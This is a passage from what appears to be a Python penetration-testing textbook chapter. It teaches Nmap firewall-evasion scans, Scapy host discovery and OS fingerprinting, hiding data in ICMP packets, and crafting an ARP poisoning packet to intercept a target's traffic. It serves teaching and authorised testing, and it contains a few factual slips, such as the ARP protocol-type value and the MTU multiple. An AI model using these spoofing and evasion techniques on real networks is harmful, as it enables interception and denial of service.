4.  By the end of this chapter, you will gain more information about ICMP and ARP packet headers which will give you a lead in the practical part which is about creating and building a custom packet (such as hiding data inside an ICMP packet and conducting the ARP poisoning attack using Scapy).

# [Python Nmap](#toc.xhtml_s159a)

Nmap is one of the most famous tools that is used for port discovery and service identification. It also has many features that perform brute force attacks as well as vulnerability identification. In the process of learning how to use the Nmap Python module, we will familiarize you with Nmap commands, how to perform port scanning based on flags, and how to bypass firewalls.

We have already learned from the previous chapter that each TCP packet buffer has control bits on its memory, such as (ACK, SYN, FIN, PSH, URG). We also learned that scanning for open ports, using ICMP echo requests, has become ineffective nowadays, like the modern network configurations and security devices implemented inside the network block ICMP ping requests or the packet being filtered. The best method in use today is to perform an SYN scan request as it does not perform a complete three-way handshake. For example, if we scan the target host blocking ICMP, the result will be as follows:

To block an ICMP request in the Linux environment

**`echo "1" >/proc/sys/net/ipv4/icmp_echo_ignore_all`**

**Note: Only SU privilege can run this command.**

The command **`-sn`**: Refers to ICMP ECHO scan:

![](images/Figure-5.1.jpg)

**Figure 5.1:** Nmap ICMP ECHO scan

However, if we use the SYN flag scan, the result will be as follows:

Command: **`nmap -sS<target host>`**

![](images/Figure-5.2.jpg)

**Figure 5.2:** Nmap SYN scan

As we can see in the preceding screenshot, we cannot rely on the ICMP ECHO scan to determine if ports are open or closed; the idea of using SYN flag scan is to stay as stealthy as possible. In addition, we do not send the ACK flag to avoid being noisy on the network. Besides, many modern firewall configurations detect malicious SYN packets; so, we can use XMAS or NULL scan which is the type of a scan that holds FIN | PSH | URG Flags: if we get no response, this means that the port is open; while if the port sends an RST flag to us, that means the port is closed.

Let’s see how to use different scanning methods using Nmap before using the Nmap Python library to create our scanning scripts. The default scanning method for Nmap is as follows:

Nmap <target host>: For scanning an entire range, we use (**`Nmap 192.168.0.0/24`**), but if we want to scan a limited number of IPs, we can use (**`Nmap 192.168.0.12-20`**). The default scanning for TCP is noisy on the network and the modern network devices and security solutions can easily detect a running port scanner and block the traffic, but Nmap provides many methods to bypass detection and firewalls. For example, if the target host is unable to handle large capabilities, then we use the fragmentation packet (**`-f`**) to bypass the firewall, **`Nmap -f <target host>`**. The fragmentation packet splits the request into small segments of the IP packet. We can use (**`-ff`**) for further breaking.

Another technique can be used, which is changing the size of the **Maximum Transmission Unit** (**MTU**). TCP uses the MTU to set the maximum size of every packet in any transmission. Since the MTU size is usually measured in bytes, Nmap has the option to change the MTU size and it should be multiplied by 16\. So, Nmap will create a packet that has the MTU custom size which confuses the firewall. Command: **`Nmap --mtu 24 <target host>`**.

# [SYN Scanning Method](#toc.xhtml_s160a)

There are various methods to bypass detection but let’s learn about the most popular scanning methods currently used by the penetration testers. One of the most frequently used methods is the SYN scan which is a scan that opens half the connection (that is, the target host will not receive an ACK). SYN scan is frequently used as it is faster and does not cause noise in the network:

**`Nmap -sS -v <target host>`**

# [ACK Scanning Method](#toc.xhtml_s161a)

Another scanning method that is used is the ACK scan. It is used when we do not get any results from full TCP scan or SYN scan and if there is an active firewall on the remote host; as some firewalls deal with the ACK requests as if it's a response to SYN packet, and, so it may provide some data, which should occur if we open TCP DUMP and monitor the traffic:

**`Nmap -sA -v <target host>`**

# [UDP Scanning Method](#toc.xhtml_s162a)

UDP scan also provides a lot of information about the target host that leads to target compromise due to network misconfigurations. The default command for the UDP scan is **`Nmap -sU -sV<target host>`**. The UDP scan takes time to get a result; hence, we can combine both TCP and UDP through the following command:

**`sudoNmap -PN -sS -sU -T4 192.168.0.100`**

Nmap also has an NSE script that bypasses firewalls, but most of the time the NSE gives us many false positives. Nmap can increase the scanning speed using (-T 1,2,3,4,5); 5 is the most aggressive scan. We can save our scanning results by using (**`-oX output.xml`**):

`sudoNmap -oX output.xml` [`www.target.com`](http://www.target.com)

# [Python Network Modules](#toc.xhtml_s163a)

Python Nmap is a Python library that helps us to use the Nmap port scanner. It allows us to manipulate the Nmap results. We can install **`Nmap`** and run:

**`sudo apt-get install Nmap for Linux`**

We can run and import the Nmap module in our Python interpreter.

**Tip: We can download Nmap for Windows from the following link [https://Nmap.org/download.html](https://Nmap.org/download.html):**

![](images/Figure-5.3.jpg)

**Figure 5.3:** Python 3 interpreter

In *[Figure 5.3](#c05.xhtml_fig5_3)*, we imported our Nmap module. In the second line, we used **`Nmap.PortScanner()`** to scan the ports in the given addresses. In the third line, we put our private IP and the required port, and so, the results were returned to us as a dictionary. If we can easily get the Nmap command line of the third line by using the **`ports.command.line()`** method, we should get the following results:

![](images/Figure-5.4.jpg)

**Figure 5.4:** Python 3 Nmap ports command line

Python Nmap has many methods. The following are some examples:

![](images/Figure-5.5.jpg)

**Figure 5.5:** Python 3 Nmap methods

As we can see in the preceding screenshot, the **`all_protocols()`** gives us the protocol of the current network that we scanned. The **`keys()`** gives us all the active ports that have been detected within our range. The last one (**`ports`**) gives us the status of the port that we mentioned.

Since we have just read about the different Nmap methods, let’s use them to create our first port scanner script:

![](images/Figure-5.6.jpg)

**Figure 5.6:** Script to perform a port scan using Nmap

As we can see in *[Figure 5.6](#c05.xhtml_fig5_6)*, we imported our Nmap module. In lines 3 to 5, we took the target host and the port as inputs from the user, along with printing how the port format would look like. It is important to print out the usage of your script to make life easier for your script’s users. In line 7, we used the port scanning method. In line 8, we scanned our target hosts and the port range required for scanning. In line 9, we printed out the Nmap command line that reads the scan method call that is equivalent to **`nmScan.scan('127.0.0.1', '22-555')`**.

In line 11, we used the (**`for`** loop) to print the generated results. We used (**`.format`**) with curly braces to reformat strings and print the results in lines order. In line 16, we used the (**`for`** loop) again to print the protocol type as (TCP or UDP). From line 21 to line 23, we used the (**`for`** loop) to print the keys to the active ports detected. When we run our script, the result will be as demonstrated in the following screenshot:

![](images/Figure-5.7.jpg)

**Figure 5.7:** Script to perform a port scan using Nmap - Execution

As we can see in *[Figure 5.7](#c05.xhtml_fig5_7)*, the script shows us the status of the open ports; the results are based on the range of the ports we gave to the script. The scanning result we have here is from the (**`syn-ack`**) method, which initiates a full TCP connection. Let us make our script more advanced by including more methods of our choice:

![](images/Figure-5.8.jpg)

**Figure 5.8:** Script to perform a port scan using different methods

As we can see in the preceding screenshot, in the beginning of our script, we imported the **`nmap`** module along with the **`colorama`** for colored results and the time module for visual input. In line 9, we used **`Port.Scanner()`** to scan our target host. Starting from line 11 to line 14, we took the IP address and the ports range as input. From line 16 to line 21, we printed the choices on the terminal to select a method of our choice. In line 23, we imported the **`tqdm`** module, which is a visual progress meter, as part of the design and we mentioned range 4 which means, *complete the meter in 4 jumps-with a 1-second interval between every jump*:

![](images/Figure-5.9.jpg)

**Figure 5.9:** Script to perform a port scan using different methods – part 2

As we can see in the second part of our script (*[Figure 5.9](#c05.xhtml_fig5_9)*), we used the if condition in line 32 since we have to choose between the three methods; we can add more methods of our choice. If we choose method one, which is the (SYN) scan, it will execute the Nmap command of the SYN scan in line 33\. In line 34, we used the **`scan.info()`** method to print all the information used above ata the beginning of the script, such as the scanning methods and ports range; all in one line. In line 48, we printed the state of the host: whether it is up or down. We used the (for loop) to print the discovered ports and used (**`.format`**) to print them in order. In the rest of the code, we used the **`elif`** condition for other methods like UDP or window scan, which are the same code; we only changed the Nmap command line.

When we execute our script, the results will be as in the following screenshot:

![](images/Figure-5.10.jpg)

**Figure 5.10:** Script to perform a port scan using different methods – Execution

As we saw in *[Figure 5.10](#c05.xhtml_fig5_10)* our script was able to perform port scanning using the SYN method scan and identified the open port on the live hosts.

# [Understanding Scapy](#toc.xhtml_s164a)

When it comes to using networking tools, there are some limitations. For example, penetration testers won’t be able to use functions that the author of the tool did not imagine; these internet tools were written for specific goals and we cannot deviate much from them. For instance, an ARP Cache Poisoning software won't let us use double 802.1q encapsulation; we can try to find a program that can send the ICMP packet with padding (I said padding, not a payload). See! as penetration testers, there is a new need every time, that requires building a new tool:

**Note: We can Download SCAPY 3 from [https://pypi.org/project/scapy-python3/#files](https://pypi.org/project/scapy-python3/#files) and install it using the following:**

**`tar –xzvfscapy-python3-0.26.tar.gz`**

**`cd scapy-python3-0.26`**

**`sudo python3 setup.py install`**

In addition, sometimes the tools can be confusing in terms of decoding and interpreting. On one hand, machines are good at decoding which is good for us - the penetration testers. On the other hand, those tools sometimes miss some important information. For example, the program will send you a response saying "The port is open" instead of "I received an SYN-ACK". It can be good for beginners but for someone who wants to know what the tool is missing; we end up using **`tcpdump–xX`**.

In addition, the existing tools give the information that is enough and sufficient from the author’s perspective, while it’s incomplete. For example: do you know a tool that provides you with results for ethernet padding?

Thus, Scapy comes to overcome such limitations. It enables you to build the packet exactly the way you want; it gives you the chance to put any desirable value in any field of choice. Scapy is generally a very powerful packet program that is capable of decoding packets, capturing them, and matching packet requests and replies. It handles many tasks such as scanning, probing, attacks, tracing, and network discovery. Let’s get more practical and start to run Scapy by typing in the terminal **`scapy`** and it will open Scapy interpreter as in the following image:

![](images/Figure-5.11.jpg)

**Figure 5.11:** Scapy Interpreter

We can see all the Scapy commands through **`lsc()`**. We can edit and change Scapy configuration through **`conf`**:

![](images/Figure-5.12.jpg)

**Figure 5.12:** Scapy configuration

We can also see the purpose of any command or function in Scapy through help (command name). For example, **`help(bind_layers)`**:

![](images/Figure-5.13.jpg)

**Figure 5.13:** Scapy function help

Let’s start! If we have a pcap file and we want to read it by using Scapy, we will use Wireshark to capture some packets by opening some websites and save them as a pcap file. We can read the pcap files from Scapy interpreter by using (**`rdpcap`**) and mentioning the pcap file path location. This is illustrated in the following screenshot:

![](images/Figure-5.14.jpg)

**Figure 5.14:** Scapy rdpcap – Reading the PCAP file

We used **`len(a)`** to get the numbers inside the pcap file (925 packets):

![](images/Figure-5.15.jpg)

**Figure 5.15:** Scapy rdpcap – Showing packets numbers in every protocol

Also, we get the numbers of TCP, UDP, and ICMP packets. But we are going to further discuss how to inspect packets in *[Chapter 6 - Network Monitoring with Python](#c06.xhtml)*.

# [Network Discovery with Scapy](#toc.xhtml_s165a)

The purpose behind network reconnaissance is to decrease the IP ranges into active and interesting hosts since port scanning can be noisy, so the chance to get caught by the **intrusion detection system** (**IDS**) gets bigger. As mentioned before, Scapy is like no other tool; when requests are made, the responses are provided, which gives the penetration testers all the information they need, as Scapy provides complete and raw data.

There are different methods to check live hosts inside a network; let’s start with the ICMP method:

![](images/Figure-5.16.jpg)

**Figure 5.16:** Scapy IP object characteristics

Let’s start Scapy! In the preceding screenshot, the first object we want to assign is an IP; so we type **`IP()`**. Then we want to assign the IP object to a variable. We can see the object’s characteristics by typing **`ip.display()`** showing the IP version, **Time to Live** (**TTL**) which is pointed to the number of hops or time that packet is set to exist inside a network before being discarded by a router, source, destination IP, and other characteristics. All the values inside the object can be changed by setting a new value through typing value characteristics. An example is provided in the following screenshot:

![](images/Figure-5.17.jpg)

**Figure 5.17:** Scapy changing IP values

We changed the destination IP by mentioning value characteristics (**`ip.dst = “192.168.0.118”`**). As we can see, when we typed **`ip.display(),`** the destination IP was updated and the source IP was automatically updated.

**Note: Scapy will use the default values for all packet fields if we do not edit those fields.**

*** IP source is updated based on the routing table.**

*** The source MAC address is chosen based on the output interface.**

*** Both the Ethernet type and IP protocol are selected by the upper layer.**

We can view all the IP default values by typing **`ls (IP)`**:

![](images/Figure-5.18.jpg)

**Figure 5.18:** Scapy IP default values

*[Figure 5.18](#c05.xhtml_fig5_18)* shows the IP default values and we can change any value of our choice:

![](images/Figure-5.19.jpg)

**Figure 5.19:** Scapy ICMP object

In *[Figure 5.19](#c05.xhtml_fig5_19)*, we created an ICMP object and assigned it to the ping variable by typing **`ping = ICMP()`** and then showing the object’s characteristics by typing **`ping.display()`**; as we can see by default it’s an ECHO request. Then we sent the packet with **`sr1`** with **`ip`** and **`ping`**, which means “sent and received 1 packet”. We can see the results of the reply of the packet we have sent by typing **`windows.display()`** as the following screenshot:

![](images/Figure-5.20.jpg)

**Figure 5.20:** Scapy Windows packet display

As we can see in the reply results, it’s an ECHO-reply. Also, we should notice that the **`ttl`** value is 128, which indicates that the target machine is a Windows machine. MACOS machine has 60 or 64 ttl values. Now let’s send a packet to a Linux machine and see the differences:

![](images/Figure-5.21.jpg)

**Figure 5.21:** Scapy Linux packet display

As we can see in *[Figure 5.21](#c05.xhtml_fig5_21)*, we changed our destination IP to be pointing to our Linux machine and after showing the packet display, we noticed that the **`ttl`** value has changed to 64; as the Windows machine **`ttl`** time starts with 128, while Linux machine value starts with 64\. This is one of the simplest ways to fingerprint an operating system inside a network. So, let’s create a simple Python script that fingerprints and identifies operating systems; whether they are Windows-based or Linux-based:

![](images/Figure-5.22.jpg)

**Figure 5.22:** Scapy Script to identify the OS type

In the first line, we imported the names from the Scapy module. In the third line, we took the user’s input. In lines 5 and 6, we wrote the IP and ICMP objects. In line 7, we set the destination IP to be taken from the result variable. In line 8, we wrote sr1 to send one packet. In line 9, we used the if condition: if the **`ttl`** value from packet reply is less than 66, it will return the answer as Linux; if the value is bigger than 66, then the target system is Windows. We can see this in the following screenshot after script execution:

![](images/Figure-5.23.jpg)

**Figure 5.23:** Scapy script to identify the OS type - Execution

The ICMP ping method is considered one of the early methods that the penetration testers use when they identify live hosts of an internal network. So, let’s create a simple Scapy script using the ICMP method to identify live hosts:

![](images/Figure-5.24.jpg)

**Figure 5.24:** Scapy script to identify live hosts - ICMP

In *[Figure 5.24](#c05.xhtml_fig5_24)*, we imported the functions of the Scapy module and the **`sys`** module that deals with Python’s run-time environment. In line 6, we printed in the terminal the script’s function. In line 7, we set the target variable to **`sys.argv[1]`** so we could take the IP input for the user. In line 8, we set the **`icmp`** variable to the destination IP and used the ICMP method.

In line 10, we set the timeout to 10; we can modify the timeout to our choice. In lines 11 to 14, we used IF else; so, if we didn’t receive any response, then the target IP is dead; otherwise, the target IP is live:

![](images/Figure-5.25.jpg)

**Figure 5.25:** Scapy script to identify live hosts - ICMP

As we see in *[Figure 5.25](#c05.xhtml_fig5_25)*, we run the script and put the destination IP; once it received a response it returned with the result “the IP is Live”, but the other IP returned nothing, indicating that it is dead.

# [TCP SYN–ACK Ping Methods](#toc.xhtml_s166a)

There are many other methods that Scapy provides to identify live hosts for internal and external networks. As penetration testers, you are going to come across many companies or networks that disable the ICMP method. So, here comes the importance of using other methods such as SYN and ACK ping methods. Let’s have a hands-on approach to these methods. The first method we are going to use is (**`TCP SYN Ping`**):

![](images/Figure-5.26.jpg)

**Figure 5.26:** Scapy script send TCP SYN Ping

As we can see here, we imported all names from the Scapy module. In line 3, we used (**`ans,unans`**) which represents the *send and receive* functions, as they are the heart of Scapy. The first one is the list of couples (packet sent, answer), while the second one is the list of the unanswered packets. In line 3, we put the target IP that sends an empty TCP packet with SYN bit to port **`80`**; if we receive SYN/ACK or RST, this indicates that the target machine is up and running. After script execution, we got the response as in the following screenshot:

![](images/Figure-5.27.jpg)

**Figure 5.27:** Scapy script send TCP SYN ping - Execution

We can change the method by changing the flag. For example, if we want to conduct TCP ACK ping, we change the flag from **`“S”`** to **`“A”`**, as the following screenshot, which again sends a TCP packet with ACK bit set; but the difference here is that we will get a different response, as if we send an ACK packet, an RST in the response will indicate the target running machines:

![](images/Figure-5.28.jpg)

**Figure 5.28:** (Scapy script send ACK Ping - Execution

**Note: Nowadays, stateless firewalls will not filter unsolicited ACK packets, but it's better to use both SYN and ACK techniques.**

# [ARP Ping Method](#toc.xhtml_s167a)

The ARP ping is conducted if we want to discover live hosts inside an internal network/LAN. ARP is considered faster and more reliable as it operates on Layer 2, just by using ARP. ARP is the backbone for any Layer 2 communication. Note that ARP does not exist in IPV6\. Scapy has a built-in function to perform the ARP scan on our network. Let’s create a simple ARP scanner:

![](images/Figure-5.29.jpg)

**Figure 5.29:** Scapy script ARP scanner

We have imported the names in Scapy. We already know that the **`src()`** function is for sending packets and receiving responses. In the third line with the **`srp()`** function, which does the same in Layer 2 packets like (Ethernet, 802.3, and so on), we mentioned **`# ff:ff:ff:ff:ff:ff`** MAC address that indicates broadcasting, we set 2 seconds as timeout, and finally-still in line 3-we printed out the live clients with their MAC addresses as the following screenshot:

![](images/Figure-5.30.jpg)

**Figure 5.30:** Scapy Script ARP Scanner - Execution

For better-looking, colorful results on the terminal, we used the **`colorama`** module and selected a different color for MAC, IP’s as we see in lines 8 and 9:

![](images/Figure-5.31.jpg)

**Figure 5.31:** Scapy script ARP scanner – Code Design

When we run our script, the output will be as in the following screenshot:

![](images/Figure-5.32.jpg)

**Figure 5.32:** Scapy script ARP scanner – Code Design - Execution

Since we are now able to identify live hosts through ARP, let’s use the UDP ping method.

# [Scapy UDP Ping](#toc.xhtml_s168a)

If the preceding ping methods do not work, try using the UDP ping method, which will produce unreachable ICMP port errors from our live hosts. In that case, we choose any port that is most probably closed, like port **`0`**, **`1`** or **`2`**:

![](images/Figure-5.33.jpg)

**Figure 5.33:** Scapy UDP Ping

As we can see in *[Figure 5.33](#c05.xhtml_fig5_33)*, we imported the Scapy modules. Next, we selected the last octet of the required IP range to be from 100 to 128\. Then we chose port 1 as *most probably closed*. When we execute the script, it will give us the following results:

![](images/Figure-5.34.jpg)

**Figure 5.34:** Scapy UDP Ping - Execution

As we see in *[Figure 5.34](#c05.xhtml_fig5_34)*, we have sent packets using the UDP method and we received four answers and the target IP is up.

# [Scapy Traceroute](#toc.xhtml_s169a)

When it comes to Traceroute, Scapy is powerful at creating traceroute packets but let’s first understand the concept behind Traceroute. When you send packets, every packet has a **ttl** attribute which stands for **Time-To-Live**. It's a technique that lists the routers that the packet goes through them to reach the target machine. When a machine receives an IP packet, it decreases the **`ttl`** attribute by **`1`** and then passes it on. It ensures the packets do not get into infinite loops.

If the packet’s **`ttl`** runs out before it replies, the target machine will send an ICMP packet with a **`failed`** message. Scapy has a built-in function for Traceroute as shown in the following screenshot:

![](images/Figure-5.35.jpg)

**Figure 5.35:** Scapy built-in Traceroute

The most known Traceroute tools send packets with a certain TTL value and then wait for the reply before sending the next packet that could slow down the whole process; especially when there is a network node that is not responsive. We send a standard ICMP Traceroute. We send all the probes simultaneously and send the TTL 30 packets which can reach any node on the internet:

![](images/Figure-5.36.jpg)

**Figure 5.36:** Scapy ICMP Traceroute

As we can see in *[Figure 5.36](#c05.xhtml_fig5_36)*, we tracerouted an internet root IP. We received all probe requests by printing the results using **`ans.summary`**. We can get the same result by using TCP SYN Traceroute through port **`53`** as the following screenshot:

![](images/Figure-5.37.jpg)

**Figure 5.37:** Scapy TCP SYN Traceroute

We can conduct the DNS traceroute by sending a complete packet in 14 parameters of the Traceroute function, as shown in the following screenshot:

![](images/Figure-5.38.jpg)

**Figure 5.38:** Scapy DNS Traceroute

Scapy can also be used for performing different DNS requests such as finding IPv4 for a hostname:

![](images/Figure-5.39.jpg)

**Figure 5.39:** Scapy IPV4 request

As we can see in *[Figure 5.39](#c05.xhtml_fig5_39)*, we put **`8.8.8.8`** (the public DNS server) and user port **`53`** along with the request to know the “A” record of the domain “yahoo.com”. In the second line, we printed the answer:

![](images/Figure-5.40.jpg)

**Figure 5.40:** Scapy MX request

As in *[Figure 5.40](#c05.xhtml_fig5_40)*, we put **`8.8.8.8`** (the public DNS server) and user port **`53`** as well as the request to know the **`MX`** record of the domain “yahoo.com”. In the second and third line, we printed the answers by using the (**`for`**) loop.

# [Scapy Port Scanner](#toc.xhtml_s170a)

Most penetration testers use Nmap to identify open or closed ports. With Scapy, we can create a simple port scanner that can list open services on target hosts. So now, we will create a simple port scanner:

![](images/Figure-5.41.jpg)

**Figure 5.41:** Scapy port scanner

As we see in *[Figure 5.41](#c05.xhtml_fig5_41)*, we imported the functions in the Scapy module. In line 3, we took the target IP that we need to scan from the user. In line 5, we used **`ans,unans`** as representatives of the send and receive functions, **`dstas`** which takes the IP input from the target variable, and sport which is the source port. We also used – still in line 5- **`RandShort`** to apply a random source port, **`dport`** which is the port we want to check, and finally the flag **`S`** for SYN scan. In line 6, we used **`ans.summary`** to print the result:

![](images/Figure-5.42.jpg)

**Figure 5.42:** Scapy Port Scanner - Execution

Looking at the results above, we can see that the target hosts returned **`SA`** or **`SYN-ACK`** flags which indicates an open port, while RA indicates a closed port:

![](images/Figure-5.43.jpg)

**Figure 5.43:** Scapy port scanner – More detailed results

If we want to print more advanced results, we should return to line 6 in *[Figure 5.43](#c05.xhtml_fig5_43)* as we replaced the lambda with l filter and printed the flags:

![](images/Figure-5.44.jpg)

**Figure 5.44:** Scapy port scanner – More detailed results

*[Figure 5.44](#c05.xhtml_fig5_44)* includes the source IP which is our machine, the random source port, the protocol name, the scan type **`S`**, and finally our destination IP that we are testing along with the status of the port.

# [Create Custom Packet](#toc.xhtml_s171a)

Since we are now capable of creating scripts that perform network discovery operations, pinging with different methods, and port scanning, we will move to a more advanced level. Through this next step, we can create custom packets manipulating any field in the packet itself. Before we get into the practical part, we need to know more about the architecture and packet flags.

In *[Chapter 4, Python Services Identifications - Ports and Banner](#c04.xhtml)*, we learned about TCP, IP and UDP packet architecture, so we will expand our knowledge of the ICMP and ARP packets header to be able to manipulate our packets using Scapy.

# [ICMP Packet Header](#toc.xhtml_s172a)

We can consider ICMP as a means for error control messages (is that right?) that come within the IP; we can say it’s integrated with the IP. ICMP messages give you an idea of what is happening when things go wrong:

![](images/Figure-5.45.jpg)

**Figure 5.45:** ICMP Packet Header

Each ICMP packet/message has its format and is a different protocol. You need to be simply aware of this fact when dealing with firewalls. Blocking an ICMP ping request does not mean that you are blocking the ICMP ping response and the reason behind blocking ICMP by organizations is to prevent attacks conducted by attackers like Smurf Attack.

Understating an ICMP header structure is important for the penetration testers and red teamers, as many routers will only look at the ICMP header which only includes the TCP/UDP header that might be behind the ICMP data. So, a normal packet with a lot of payload or data would pass if it has the ICMP section on it; that we call ICMP tunnelling. The ICMP message structure differs based on the ICMP message type.

The type fieldworks to identify the type of ICMP message and each type uses the code differently. ICMP content may contain identification along with a sequence number. It also contains other information like IP addresses, subnet mask, etc. This depends on the type of message.

Here are some examples of the message types and codes:

*   **`Type 0–An Echo Reply`**: It is the echo reply that we received from the end machine, which is sent from the Type 8 echo.
*   **`Type 8 – An Echo Request`**: It is sent by ping.
*   **`Type 3`**: It indicates an unreachable destination - the source receives a message that a problem has occurred when delivering a packet.
*   **`Code 0`**: It indicates an unreachable net – it is sent by the router to the host in case the router does not know a route to the requested network.
*   **`Code 1`**: It Indicates an unreachable host, which is sent by the router to the host if the router can see the requested network, but not the destination node.
*   **`Code 2`**: It indicates an unreachable protocol, it will only occur if the destination host is reached, but not running UDP or TCP.
*   **`Code 3`**: It indicates an unreachable port– It will happen when the destination host is live and the TCP/IP is running, but a particular service that uses a specific port, such as a web server, is not running.

**Tip: There are many other messages and codes for ICMP. You can learn more about them through this link: [https://www.frozentux.net/iptablestutorial/chunkyhtml/x281.html](https://www.frozentux.net/iptablestutorial/chunkyhtml/x281.html).**

# [ARP Packet Header](#toc.xhtml_s173a)

**Address Resolution Protocol** (**ARP**) is one of the most significant protocols in the TCP/IP; its function is to resolve an IPV4 (32 bit) to the physical address (48-bit MAC address). So simply, ARP sends a request as a broadcast with sender MAC addresses to the entire network to know the specific MAC of an IP; the destination PC will reply with its MAC address:

![](images/Figure-5.46.jpg)

**Figure 5.46:** WireShark Layer 2 ARP Request

*[Figure 5.46](#c05.xhtml_fig5_46)* demonstrates the sender MAC and the destination layers (**`ff:ff:ff:ff:ff:ff`**) that indicates the broadcast frame. The Ethernet type is (0x0806). Let’s look more into the ARP header to have a better understanding:

![](images/Figure-5.47.jpg)

**Figure 5.47:** ARP Packet Header

*   **Hardware Type**: It specifies the hardware type used for the local network transmitting the ARP message. For example, Ethernet’s value is 1, but the field size is 2 bytes.
*   **Protocol Type**: The protocol type is like IPV4 and it's assigned with the number 20148 and in Hex (0x0800).
*   **Hardware Address Length**: It's the hardware MAC address bytes’ length which is 6 bytes.
*   **Protocol Address Length**: It's the IPV4 length which is 4 bytes.
*   **Opcode**: It shows the nature of the ARP message; 1 for the ARP request and 2 for the ARP reply
*   **Sender Hardware Address**: It’s the MAC address of layer 2 which is the MAC address of the sender.
*   **Sender Protocol Address**: The IPV4 address of the device which sends the message
*   **Target Hardware Address**: It’s the receiver’s MAC address. Note that the field is ignored in the request.
*   **Target Protocol Address**: It’s the IPV4 of the receiver.

Since we have understood how the ARP and ICMP packets work and the fields inside each of them, let’s jump to the practical part. First of all, let's have a look at the list of protocols supported by Scapy; we can access this list by typing ls() in the Scapy terminal:

![](images/Figure-5.48.jpg)

**Figure 5.48:** Scapy Supported Protocols

We can choose any protocol of our choice and access its functions by typing in the Scapy Terminal: **`ls(UDP)`** or **`ls(TCP)`**.

![](images/Figure-5.49.jpg)

**Figure 5.49:** Scapy UDP protocol functions

Now we are going to create a Scapy script that can modify the sequence number inside the TCP packet:

![](images/Figure-5.50.jpg)

**Figure 5.50:** Scapy packet with custom sequence number

As seen in *[Figure 5.50](#c05.xhtml_fig5_50)*, we imported the functions in the Scapy module. In line 4, we took the target IP as input from the user. In line 6, we created a function named **`packet_seq`**. In line 7, we put the target hosts that would receive our modifying packet and source IP addresses.

Also, we put **`333`** as our source port and **`445`** SMB as the destination port. We set the sequence number to be (**`112233`**). In lines 7 and 8, we commanded our script to use our interface **`eth0`**; it is important to use the interface that the destination uses. Finally, we call the function a name to execute:

![](images/Figure-5.51.jpg)

**Figure 5.51:** Scapy packet with custom sequence number - Execution

As we can see in *[Figure 5.51](#c05.xhtml_fig5_51)*, the script has been executed and it sent 1 packet to the target host. To verify, let’s use Wireshark or TCP DUMP to see the request:

![](images/Figure-5.52.jpg)

**Figure 5.52:** Scapy packet with custom sequence number - Execution

As we see in *[Figure 5.52](#c05.xhtml_fig5_52)*, the source port is **`333`** and destination port is **`445`** and that the sequence number is **`112233`** which is used to keep track of every byte sent outward by a machine, so if the TCP packet contains **`112233`** bytes of data that means the sequence number will be increased by **`112233`** after the packet is transmitted.

# [Hiding Data inside ICMP Packet](#toc.xhtml_s174a)

Steganography is the art of hiding data inside the image or audio files and send them over or out of the network. One of the techniques used to hide data is using the ICMP protocol to send a limited data amount hidden inside an ICMP packet; since sending large amounts of data will draw attention. So, let’s take it further and try to send a text message inside an ICMP packet from one machine to another:

![](images/Figure-5.53.jpg)

**Figure 5.53:** ScapyICMP packet

First, we defined object (s) as layer 3 (IP Packet). Second, we defined the destination IP. Then we defined object (**`sm`**) as layer 4\. When we show the ICMP type through **`display()`**, it shows that it’s echo-request.

**Note: Many people consider ICMP as layer 4 since it is encapsulated in IP packets, but ICMP is a vital section in IP protocol; so, we can consider it as layer 3.**

![](images/Figure-5.54.jpg)

**Figure 5.54:** Scapy ICMP packet – Request Sent

When we type **`r1(s/sm)`**, it sends the packet and we receive the reply and see the padding section in the packet showing that the packet holds only zeros:

![](images/Figure-5.55.jpg)

**Figure 5.55:** Crafting ICMP Packet – Request Sent& Reply Received

If we want to add some text inside the ICMP packet, we type **`sr1(s/sm/”ifconfig.dk”)`** and run WireShark on the target machine; we will see in the reply section that it contains our text as **`ipconfig.dk`**.

# [Scapy ARP Poisoning](#toc.xhtml_s175a)

As we have learned, ARP is used to resolve IP to MAC address. So simply, we sent an ARP request to receive reply packets including information about the network. In ARP, there is no authentication since it was designed for efficiency, not for security; so, anyone can link his/her MAC address with a legitimate IP address or server on the network (LNA). So, once the MAC address is linked to a real IP address, the getaway receives this message and informs all other devices of these changes. Hence, any traffic from the targeted devices will travel through your machine. Then we can intercept or modify the communication before it reaches its destination; this is called ARP Poisoning or Man-in-the-middle attack. Also, ARP Poisoning can cause a denial-of-service attack by simply dropping the packets and does not forward them to their destination. Scapy is very efficient in creating an ARP poisoning attack. So, let’s build a packet launching this attack using Scapy:

![](images/Figure-5.56.jpg)

**Figure 5.56:** Crafting ARP packet – ARP Poisoning

In *[Figure 5.56](#c05.xhtml_fig5_56)*, we set the ARP packet to object (s). The **`pdst`** is the target IP (**`192.168.1.103`**) where the ARP request should go. We set **`hwsrc`** to our fake MAC addresses **`11:22:11:22:11:22`**. As for the **`psrc`**, we put the value **`1.1.1.1`**, which is the IP, to update in the target's ARP table. Finally, **`hwdst`** is for **`ff:ff:ff:ff:ff:ff`** which means it’s a broadcast packet. We can verify our inputs by typing **`s.display()`**. The last step is to send the packet by typing send(s):

![](images/Figure-5.57.jpg)

**Figure 5.57:** Crafting ARP packet – ARP Poisoning - WireShark

As we can see above, we used WireShark on the target machine to capture the packets and we can also see the APR packet. The target machine replies with a packet to IP address 1.1.1.1 on MAC address 11:22:11:22:11:22, which means that the machine accepted the packet as a valid one:

![](images/Figure-5.58.jpg)

**Figure 5.58:** Crafting ARP Packet – ARP Table

We verified our packet on the target machine by viewing its ARP table through the command **`arp –a`** and so the ARP table is updated as shown in the preceding screenshot.

When it comes to network monitoring, Scapy has many functions and capabilities. In this chapter, we used WireShark to capture our requests and responses; in the next chapter, however, we will use Scapy to monitor our network and modify what we want to see in the captured traffic.

# [Summary](#toc.xhtml_s176a)

In the first part of this chapter, we started by learning about Nmap and how to perform port scanning through different methods. Then we learned how to import the Nmap module in our Python script to conduct a port scanning script using methods of our choice such as SYN–ACK and UDP. We learned about Scapy; what it does, and how to access its functions and edit its configuration. We also learned how to identify a target operating system type by reading the TTL values and how to identify live hosts using different methods.

In the third part of the chapter, we learned how to perform Traceroute using ICMP, SYN, and DNS, and how to conduct port scanning using Scapy. In the last part of this chapter, we learned about ARP and ICMP packet headers and understood the fields inside each of them. We practically learned how to hide data inside an ICMP packet and how to conduct an ARP poisoning attack using Scapy. In the next chapter, we will learn how to monitor our network and sniff packets using the Python socket module. We will extend our knowledge of Scapy by learning the way to monitor Layer 4 TCP and UDP, and Layer 3 ICMP and ARP. We will also learn how to use PyGeoIP in tracing.

# [Multiple Choice Questions](#toc.xhtml_s177a)

# [General Questions](#toc.xhtml_s178a)

1.  In Scapy, the Ethernet type and IP protocol are selected by the upper layer. True/False
